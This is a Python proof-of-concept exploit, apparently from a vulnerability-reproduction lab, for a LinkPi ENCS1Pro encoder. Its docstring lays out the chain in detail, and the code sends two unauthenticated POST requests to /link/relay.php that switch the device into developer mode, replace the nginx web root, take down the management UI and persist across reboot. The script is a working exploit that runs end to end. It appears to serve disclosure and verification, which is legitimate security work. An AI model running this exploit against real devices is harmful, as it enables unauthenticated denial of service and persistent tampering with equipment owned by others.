#!/usr/bin/env python3
"""VULN-relay-developerconf-webroot-switch - LinkPi ENCS1Pro (SS928V100) 20260930
unauthenticated developer-mode switch and nginx Web-root replacement through
POST /link/relay.php -> Link\\Ctx\\Conf::updateDeveloperConf.

Chain (all through the nginx front-end on port 80, no authentication):

  1. /link/webflex/link/relay.php dispatches any Link\\Ctx\\* method from a
     JSON body {"url":"<Class>/<func>","data":...} without link/session.php
     (the same unauthenticated dispatcher behind CVE-2026-155911).

  2. Link\\Ctx\\Conf::updateDeveloperConf (link/ctx/conf.php 343-360):
         if (!$param["enable"]) { cp default.conf web.conf ... }
         else                    exec("/link/script/shell/mk_nginx_dev.sh");
         file_put_contents('/link/script/config/developer.json', json_encode($param));
     mk_nginx_dev.sh reads developer.json `.current` -> /link/script/project/<current>/project.json,
     renders /usr/nginx/conf/script.conf from that project (web.root / config.root /
     entryPage / nginx include), and when script.conf differs from web.conf it
     copies script.conf over /usr/nginx/conf/web.conf (+ script_rtmp.conf) and
     reloads nginx (`procExists nginx` -> nginx -p /usr/nginx -s reload).

     The developer.json write happens AFTER mk_nginx_dev.sh ran, so the factory
     value (enable=false, current=EncoderJS, whose project has no web root at
     /link/script/project/EncoderJS/webflex) is used on the first call -> no
     web.conf change.  The SECOND call applies the current=LCD value written by
     the first call -> the LCD project web root /link/script/project/LCD/web
     replaces /link/webflex in web.conf and nginx is reloaded.

  3. Observable over HTTP (no credentials, no cookie):
     before: GET /login.php      -> 200, /link/webflex login page
                                  ("width: 350px", "vue.hooks.js"; 9,132 bytes)
             GET /link/monitor.php -> 200 JSON {"status":"error","msg":"无效的请求地址"}
             GET /dashboard.php   -> 302 /login.php
     after:  GET /login.php      -> 200, LCD project login page
                                  ("width: 380px", "ignore.ele.plugin.js"; 7,739 bytes)
             GET /link/monitor.php -> 404 (file exists only under /link/webflex)
             GET /dashboard.php   -> 404 (ENCS1Pro management UI entry page gone)

     Persistence: /link/script/config/developer.json is left with
     enable=true,current=LCD, and the firmware scripts read that file at boot
     (app.sh line 186 switches default_programs to the developer branch which
     no longer contains Encoder/Monitor/OLED/PTZ/PortCtrl/mqtt, service.sh line 6
     loads /link/script/config/service.json instead of /link/config/service.json,
     filesystem.sh line 67 flashes project oem files).  Boot-time consequences
     are read from those scripts, not exercised by this PoC.

Lab note: the container runs the vendor nginx under qemu-aarch64-static, so
`ps -eo comm` shows qemu-aarch64-st instead of nginx and mk_nginx_dev.sh's
`procExists nginx` would take the "start a second master" branch which fails to
bind in the container.  The lab setup therefore restarts nginx from a copy of
qemu named `nginx` (see REPORT §4) so the process name matches the device.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


WEBFLEX_MARKERS = ("width: 350px", "vue.hooks.js")
LCD_MARKERS = ("width: 380px", "ignore.ele.plugin.js")


def looks_webflex(body):
    return all(m in body for m in WEBFLEX_MARKERS) and not any(m in body for m in LCD_MARKERS)


def looks_lcd(body):
    return all(m in body for m in LCD_MARKERS) and not any(m in body for m in WEBFLEX_MARKERS)


def set_dev_mode(base):
    payload = json.dumps({"url": "conf/updateDeveloperConf",
                          "data": {"enable": True, "current": "LCD"}}).encode("utf-8")
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"}, data=payload)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. control: the Web UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: the login page is the ENCS1Pro /link/webflex one
    st, _, body = http_request(base + "/login.php")
    checks.add("control: GET /login.php -> 200 /link/webflex page (width: 350px, vue.hooks.js)",
               st == 200 and looks_webflex(body),
               "HTTP %s len=%d webflex_markers=%s" % (st, len(body), all(m in body for m in WEBFLEX_MARKERS)))

    # 3. control: /link/monitor.php is served from the webflex web root
    st, _, body = http_request(base + "/link/monitor.php")
    checks.add("control: GET /link/monitor.php -> 200 JSON error (API file served from /link/webflex)",
               st == 200 and '"status"' in body and "error" in body,
               "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 4. trigger #1: unauthenticated updateDeveloperConf -> writes developer.json
    st, _, body = set_dev_mode(base)
    checks.add("trigger 1: POST /link/relay.php conf/updateDeveloperConf (enable=true,current=LCD) -> 保存成功",
               st == 200 and "success" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 5. control: first call did not switch yet (mk_nginx_dev.sh ran before developer.json was written)
    st, _, body = http_request(base + "/login.php")
    checks.add("control: after call 1 GET /login.php still /link/webflex (mk_nginx_dev.sh read the old developer.json)",
               st == 200 and looks_webflex(body), "HTTP %s len=%d" % (st, len(body)))

    # 6. trigger #2: same unauthenticated call applies the LCD project web root and reloads nginx
    st, _, body = set_dev_mode(base)
    checks.add("trigger 2: POST /link/relay.php conf/updateDeveloperConf again -> 保存成功",
               st == 200 and "success" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 7. verify: the served login page is now the LCD project one
    ok, body = False, ""
    deadline = time.time() + 15
    st = 0
    while time.time() < deadline:
        st, _, body = http_request(base + "/login.php")
        if st == 200 and looks_lcd(body):
            ok = True
            break
        time.sleep(0.25)
    checks.add("verify: GET /login.php -> LCD project page (width: 380px, ignore.ele.plugin.js)",
               ok, "HTTP %s len=%d" % (st, len(body)))
    if ok:
        evidence_parts.append("GET /login.php -> LCD project page (%d bytes)" % len(body))

    # 8. verify: /link/monitor.php no longer exists under the new document root
    st, _, body = http_request(base + "/link/monitor.php")
    checks.add("verify: GET /link/monitor.php -> 404 (web root replaced; file exists only in /link/webflex)",
               st == 404, "HTTP %s body[:60]=%r" % (st, body[:60]))
    if st == 404:
        evidence_parts.append("/link/monitor.php -> 404")

    # 9. verify: the ENCS1Pro management UI entry page is gone as well
    st, _, body = http_request(base + "/dashboard.php")
    checks.add("verify: GET /dashboard.php -> 404 (ENCS1Pro management page no longer served)",
               st == 404, "HTTP %s body[:60]=%r" % (st, body[:60]))

    # 10. verify: the change persists (no timing-only effect)
    time.sleep(1.0)
    st, _, body = http_request(base + "/login.php")
    checks.add("verify: GET /login.php 1s later -> still LCD project page (persistent)",
               st == 200 and looks_lcd(body), "HTTP %s len=%d" % (st, len(body)))

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or
               "unauthenticated developer mode switch replaced the nginx web root")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
